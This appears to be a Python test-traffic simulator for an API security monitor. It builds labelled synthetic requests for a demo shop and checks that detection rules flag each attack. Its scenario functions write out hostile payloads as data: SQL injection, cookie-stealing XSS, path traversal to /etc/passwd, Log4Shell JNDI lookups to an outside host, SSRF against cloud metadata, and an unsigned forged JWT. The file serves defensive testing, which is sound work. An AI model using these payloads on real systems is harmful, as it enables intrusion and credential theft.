"""Labelled synthetic API traffic for tests and demos. It is not evidence of accuracy on real traffic (Phase 26 uses
public datasets for that); it shows that every check, rule and queue works end to end.

Each scenario is one batch: normal users of the demo shop API (data/api_inventory.json) plus one kind of attack, with
the signals that attack must raise. Addresses are documentation ranges: users 203.0.113.0/24, attackers 198.51.100.0/24.

  python3 -m app.apisec.simulate                       run every scenario in this process (a throw-away audit DB)
  python3 -m app.apisec.simulate --post http://localhost:8000   send every scenario to a running API
  python3 -m app.apisec.simulate --list                the scenarios and what each must raise
  python3 -m app.apisec.simulate --scenario bola --show print one batch as JSON
"""
import argparse
import base64
import json
import random
import sys
import time
import urllib.request

USERS = 8
BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36"


def b64(data: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(data, separators=(",", ":")).encode()).decode().rstrip("=")


def jwt(subject: str, expires: float, alg: str = "HS256", rng: random.Random | None = None, jti: str | None = None) -> str:
    rng = rng or random.Random(0)
    signature = "" if alg == "none" else base64.urlsafe_b64encode(rng.randbytes(32)).decode().rstrip("=")
    claims = {"sub": subject, "exp": int(expires), **({"jti": jti} if jti else {})}
    return f"{b64({'alg': alg, 'typ': 'JWT'})}.{b64(claims)}.{signature}"


class Traffic:
    """Builds the records of one batch, with time moving forward a little for every request."""

    def __init__(self, start: float, seed: int):
        self.now, self.rng, self.records = start, random.Random(seed), []

    def add(self, ip, method, path, status, step=1.0, **extra):
        self.now += step
        record = {"ts": round(self.now, 3), "client_ip": ip, "method": method, "path": path, "status": status,
                  "user_agent": extra.pop("user_agent", BROWSER)}
        record.update(extra)
        self.records.append(record)
        return record

    def user(self, number: int, role: str = "user") -> dict:
        name = f"user{number}"
        return {"subject": name, "role": role, "token_id": f"tok-{number}",
                "jwt": jwt(name, self.now + 3600, rng=self.rng)}

    def normal_users(self):
        """Eight people using the shop: log in, look around, open their own profile and orders, sometimes buy."""
        start = self.now
        for number in range(1, USERS + 1):
            self.now = start + number * 3
            ip, uid = f"203.0.113.{10 + number}", 1000 + number
            self.add(ip, "POST", "/api/v1/auth/login", 200, body={"username": f"user{number}", "password": "x" * 12}, geo="IN")
            auth = self.user(number)
            self.add(ip, "GET", "/api/v1/users/me", 200, step=2, auth=auth)
            for product in self.rng.sample(range(1, 300), 5):
                self.add(ip, "GET", f"/api/v1/products/{product}", 200, step=4, auth=auth)
            self.add(ip, "GET", "/api/v1/search", 200, step=3, query="q=red+running+shoes&limit=20", auth=auth)
            self.add(ip, "GET", f"/api/v1/users/{uid}", 200, step=2, auth=auth, owner=f"user{number}",
                     response={"sample": json.dumps({"id": uid, "name": f"User {number}", "email": f"user{number}@example.org"})})
            self.add(ip, "GET", f"/api/v1/orders/{5000 + number}", 200, step=2, auth=auth, owner=f"user{number}")
            if number % 2:
                self.add(ip, "POST", "/api/v1/orders", 201, step=5, auth=auth, body={"product_id": 17, "quantity": 1})
        self.now = start + USERS * 3 + 60


def bola(t: Traffic):
    auth = {"subject": "user90", "role": "user", "token_id": "tok-90", "jwt": jwt("user90", t.now + 3600, rng=t.rng)}
    for uid in range(1000, 1040):
        mine = uid % 4 == 0  # the API lets a quarter through: broken object-level authorization
        sample = json.dumps({"id": uid, "email": f"person{uid}@example.org", "backup": f"p{uid}@mail.example.net", "phone2": f"x{uid}@example.com"})
        t.add("198.51.100.10", "GET", f"/api/v1/users/{uid}", 200 if mine else 403, step=1.5, auth=auth,
              owner=f"user{uid - 990}" if mine else None, response={"sample": sample} if mine else {})


def stuffing(t: Traffic):
    for number in range(40):
        success = number in (7, 21, 33)
        t.add("198.51.100.20", "POST", "/api/v1/auth/login", 200 if success else 401, step=1.2, user_agent="python-requests/2.32",
              body={"username": f"victim{number}@example.org", "password": f"Summer{number}!"})


def takeover(t: Traffic):
    for number, country in enumerate(["BR", "RU", "VN", "NG", "US"]):
        ip = f"198.51.100.{31 + number}"
        t.add(ip, "POST", "/api/v1/auth/login", 200, step=5, body={"username": "user77", "password": "x" * 12}, geo=country)
        t.add(ip, "GET", "/api/v1/users/me", 200, step=2, auth={"subject": "user77", "role": "user"}, geo=country)


def stolen_token(t: Traffic):
    auth = {"subject": "user55", "role": "user", "token_id": "tok-stolen-55"}
    for number in range(5):
        for _ in range(3):
            t.add(f"198.51.100.{41 + number}", "GET", "/api/v1/orders", 200, step=3, auth=auth)


def scraping(t: Traffic):
    for product in range(1, 401):
        t.add("198.51.100.50", "GET", f"/api/v1/products/{product}", 200, step=0.07, user_agent="Scrapy/2.11 (+https://scrapy.org)")


def recon_sweep(t: Traffic):
    auth = t.user(60)
    for path in ["/api/v1/users/me", "/api/v1/users/1001", "/api/v1/orders/5001", "/api/v1/orders", "/api/v1/products", "/api/v1/products/3",
                 "/api/v1/search", "/api/v1/admin/users"]:
        t.add("198.51.100.60", "GET", path, 200 if "admin" not in path else 403, step=2, auth=auth)
    for method, path, status in [("POST", "/api/v1/auth/otp/send", 200), ("POST", "/api/v1/auth/refresh", 200), ("POST", "/api/v1/webhooks", 400),
                                 ("DELETE", "/api/v1/admin/users/4", 403)]:
        t.add("198.51.100.60", method, path, status, step=2, auth=auth)


def fuzzing(t: Traffic):
    for word in ["admin", "backup", "config", "debug", "env", "git", "graphql", "internal", "logs", "metrics", "old", "private", "status",
                 "swagger", "test", "tmp", "upload", "v2", "v3", "actuator", "console", "dashboard", "export", "health", "keys"]:
        t.add("198.51.100.70", "GET", f"/api/v1/{word}", 404, step=0.5, user_agent="Fuzz Faster U Fool v2.1.0 ffuf/2.1.0")


def sql_injection(t: Traffic):
    error = "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version"
    for query in ["q=shoes'", "q=' OR 1=1--", "q=x' UNION SELECT username,password FROM users--", "q=1;WAITFOR DELAY '0:0:5'--",
                  "q=%27%20or%20%271%27%3D%271", "q=1' AND SLEEP(5)#"]:
        t.add("198.51.100.80", "GET", "/api/v1/search", 500, step=2, query=query, response={"sample": error})


def script_and_traversal(t: Traffic):
    t.add("198.51.100.81", "GET", "/api/v1/search", 200, step=2, query="q=%3Cscript%3Ealert(document.cookie)%3C/script%3E")
    t.add("198.51.100.81", "GET", "/api/v1/search", 200, step=2, query="q=<img src=x onerror=alert(1)>")
    t.add("198.51.100.81", "GET", "/api/v1/products/1", 400, step=2, query="image=../../../../etc/passwd")
    t.add("198.51.100.81", "GET", "/api/v1/products/2", 400, step=2, query="image=..%2F..%2F..%2Fwindows%2Fwin.ini")


def log4shell(t: Traffic):
    t.add("198.51.100.82", "GET", "/api/v1/products", 200, user_agent="${jndi:ldap://203.0.113.200:1389/a}")
    t.add("198.51.100.82", "GET", "/api/v1/search", 200, query="q=${${lower:j}ndi:${lower:l}dap://x.example/a}", step=2)


def ssrf(t: Traffic):
    auth = t.user(83)
    for target in ["http://169.254.169.254/latest/meta-data/iam/security-credentials/", "http://127.0.0.1:6379/", "gopher://10.0.0.5:11211/_stats"]:
        t.add("198.51.100.83", "POST", "/api/v1/webhooks", 201, step=3, auth=auth, body={"url": target, "events": ["order.created"]})


def function_level(t: Traffic):
    auth = t.user(84)
    t.add("198.51.100.84", "GET", "/api/v1/admin/users", 200, step=2, auth=auth)
    t.add("198.51.100.84", "DELETE", "/api/v1/admin/users/1003", 204, step=2, auth=auth)


def mass_assignment(t: Traffic):
    auth = t.user(85)
    t.add("198.51.100.85", "PATCH", "/api/v1/users/1085", 200, step=2, auth=auth, owner="user85",
          body={"name": "Eve", "role": "admin", "is_admin": True, "balance": 99999})


def unsigned_token(t: Traffic):
    forged = jwt("admin", t.now + 3600, alg="none")
    for path in ["/api/v1/users/me", "/api/v1/admin/users"]:
        t.add("198.51.100.86", "GET", path, 200, step=2, auth={"jwt": forged, "role": "admin"})


def expired_token(t: Traffic):
    stale = jwt("user87", t.now - 86400, rng=t.rng)
    for path in ["/api/v1/users/me", "/api/v1/orders"]:
        t.add("198.51.100.87", "GET", path, 200, step=2, auth={"subject": "user87", "role": "user", "jwt": stale})


def otp_flood(t: Traffic):
    for number in range(30):
        t.add("198.51.100.88", "POST", "/api/v1/auth/otp/send", 200, step=3, body={"phone": f"+9198{number:08d}"})


def secret_leak(t: Traffic):
    auth = t.user(89)
    leaked = json.dumps({"id": 1089, "name": "User 89", "integration": {"aws_key": "AKIAIOSFODNN7EXAMPLE", "region": "ap-south-1"}})
    t.add("198.51.100.89", "GET", "/api/v1/users/me", 200, step=2, auth=auth, response={"sample": leaked})


def error_storm(t: Traffic):
    auth = t.user(91)
    trace = 'Traceback (most recent call last):\n  File "/srv/shop/orders.py", line 88, in create\nKeyError: quantity'
    for number in range(25):
        t.add("198.51.100.91", "POST", "/api/v1/orders", 500, step=2, auth=auth, body={"product_id": number, "quantity": {"$gt": ""}},
              response={"sample": trace})


def shadow_api(t: Traffic):
    auth = t.user(92)
    t.add("198.51.100.92", "GET", "/api/v0/users/1092", 200, step=2, auth=auth, owner="user92")
    t.add("198.51.100.92", "PUT", "/api/v1/orders", 405, step=2, auth=auth)
    t.add("198.51.100.92", "GET", "/api/v1/products", 200, step=2, query="limit=100000", auth=auth)


# name -> (builder, attacker addresses, signals each must raise, what the attack is)
SCENARIOS = {
    "bola": (bola, ["198.51.100.10"], ["api.id_enumeration", "api.foreign_object", "api.object_denials"], "walks user ids; a quarter come back (API1)"),
    "credential_stuffing": (stuffing, ["198.51.100.20"], ["api.many_accounts", "api.login_failures"], "40 accounts tried from one address (API2)"),
    "account_takeover": (takeover, [f"198.51.100.{31 + n}" for n in range(5)], ["api.account_spread"], "one account from 5 countries at once (API2)"),
    "stolen_token": (stolen_token, [f"198.51.100.{41 + n}" for n in range(5)], ["api.token_shared"], "one token from 5 addresses (API2)"),
    "scraping": (scraping, ["198.51.100.50"], ["api.rate_burst"], "400 product pages in 28 seconds (API4)"),
    "recon_sweep": (recon_sweep, ["198.51.100.60"], ["api.endpoint_sweep"], "calls 12 of the 15 endpoints in 24 seconds"),
    "fuzzing": (fuzzing, ["198.51.100.70"], ["api.not_found_storm", "api.unlisted_endpoint", "api.scanner_agent"], "25 guessed paths with ffuf, all 404 (API9)"),
    "sql_injection": (sql_injection, ["198.51.100.80"], ["api.sql_injection", "api.database_error"], "SQL injection; the database answers with errors"),
    "script_and_traversal": (script_and_traversal, ["198.51.100.81"], ["api.script_injection", "api.path_traversal"], "XSS and ../ in parameters"),
    "log4shell": (log4shell, ["198.51.100.82"], ["api.jndi_lookup"], "${jndi:...} in the user agent and a parameter"),
    "ssrf": (ssrf, ["198.51.100.83"], ["api.internal_address"], "webhook pointed at cloud metadata and localhost (API7)"),
    "function_level": (function_level, ["198.51.100.84"], ["api.role_mismatch"], "a user calls admin functions, and they work (API5)"),
    "mass_assignment": (mass_assignment, ["198.51.100.85"], ["api.privileged_field_write"], "a user sets role=admin on itself (API3)"),
    "unsigned_token": (unsigned_token, ["198.51.100.86"], ["api.unsigned_token"], "a token with alg none is accepted (API2)"),
    "expired_token": (expired_token, ["198.51.100.87"], ["api.expired_token_accepted"], "a day-old token still works (API2)"),
    "otp_flood": (otp_flood, ["198.51.100.88"], ["api.flow_abuse"], "30 one-time codes in 90 seconds, limit 5 (API6)"),
    "secret_leak": (secret_leak, ["198.51.100.89"], ["api.secret_exposed"], "an AWS key in a profile response (API3)"),
    "error_storm": (error_storm, ["198.51.100.91"], ["api.error_storm", "api.stack_trace"], "25 requests, 25 server errors with stack traces (API8)"),
    "shadow_api": (shadow_api, ["198.51.100.92"], ["api.retired_endpoint", "api.oversized_request"], "old v0 endpoint and a page size of 100000 (API9, API4)"),
}
NORMAL = [f"203.0.113.{10 + n}" for n in range(1, USERS + 1)]


def build(name: str, start: float | None = None, seed: int = 25) -> dict:
    builder = SCENARIOS[name][0]
    traffic = Traffic(start if start is not None else time.time() - 600, seed)
    traffic.normal_users()
    builder(traffic)
    return {"source": "simulator", "records": traffic.records}


def judge(name: str, answer: dict) -> list[str]:
    """What is wrong with the answer to one scenario: an attacker not raised, a signal missing, a normal user raised."""
    _, attackers, expected, _ = SCENARIOS[name]
    raised = {item["client"]: item for item in answer["verdicts"]}
    problems = [f"normal user {ip} was raised ({raised[ip]['final_action']})" for ip in NORMAL if ip in raised]
    for ip in attackers:
        if ip not in raised:
            problems.append(f"attacker {ip} was allowed")
            continue
        missing = [signal for signal in expected if signal not in raised[ip]["signals"]]
        if missing:
            problems.append(f"attacker {ip} lacks {', '.join(missing)}")
    return problems


def run(send, names: list[str]) -> int:
    """send(batch) -> answer. Prints one line per scenario; returns the number of failed scenarios."""
    failed = 0
    start = time.time() - 24 * 3600  # each scenario 10 minutes after the last, so their windows never overlap
    print(f"{'scenario':<22} {'final':<11} {'queue':<15} {'OWASP':<22} signals")
    for number, name in enumerate(names):
        answer = send(build(name, start + number * 600))
        problems = judge(name, answer)
        failed += bool(problems)
        attacker = next((item for item in answer["verdicts"] if item["client"] == SCENARIOS[name][1][0]), None)
        if attacker:
            print(f"{name:<22} {attacker['final_action']:<11} {attacker['queue']:<15} {','.join(attacker['owasp']) or '-':<22} {', '.join(attacker['signals'][:4])}")
        else:
            print(f"{name:<22} {'ALLOW':<11} {'-':<15} {'-':<22} -")
        for problem in problems:
            print(f"    FAIL: {problem}")
    print(f"\nScenarios: {len(names)}   passed: {len(names) - failed}   failed: {failed}")
    return failed


def post_to(base: str, mode: str = "baseline_only"):
    def send(batch: dict) -> dict:
        request = urllib.request.Request(base.rstrip("/") + f"/ingest/api?mode={mode}", data=json.dumps(batch).encode(),
                                         headers={"Content-Type": "application/json"}, method="POST")
        with urllib.request.urlopen(request, timeout=60 if mode == "baseline_only" else 600) as response:
            return json.loads(response.read())
    return send


def in_process(mode: str = "baseline_only"):
    """Run against this process with a throw-away audit database, key and token, so a real log is never touched."""
    import tempfile
    from pathlib import Path

    from app.apisec import collect
    from app.apisec.records import ApiBatch
    from app.assurance import isolated

    folder = tempfile.TemporaryDirectory(prefix="apisim-")
    isolated(Path(folder.name)).__enter__()  # stays in place until the process ends
    collect.reset_windows()
    return lambda batch, keep=folder: collect.ingest(ApiBatch(**batch), mode)


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--post", metavar="URL", help="send the batches to a running API, e.g. http://localhost:8000")
    parser.add_argument("--scenario", action="append", choices=sorted(SCENARIOS), help="run only this scenario (repeatable)")
    parser.add_argument("--list", action="store_true", help="list the scenarios")
    parser.add_argument("--show", action="store_true", help="print the batch of the chosen scenario as JSON and stop")
    parser.add_argument("--mode", choices=["baseline_only", "adaptive"], default="baseline_only",
                        help="baseline_only (default): the rules decide, fast and the same every run; adaptive: the router may call the local AI")
    args = parser.parse_args(argv)
    names = args.scenario or list(SCENARIOS)
    if args.list:
        for name, (_, attackers, signals, what) in SCENARIOS.items():
            print(f"{name:<22} {what}\n{'':<22} must raise: {', '.join(signals)}")
        return 0
    if args.show:
        print(json.dumps(build(names[0]), indent=1))
        return 0
    return 1 if run(post_to(args.post, args.mode) if args.post else in_process(args.mode), names) else 0


if __name__ == "__main__":
    sys.exit(main())
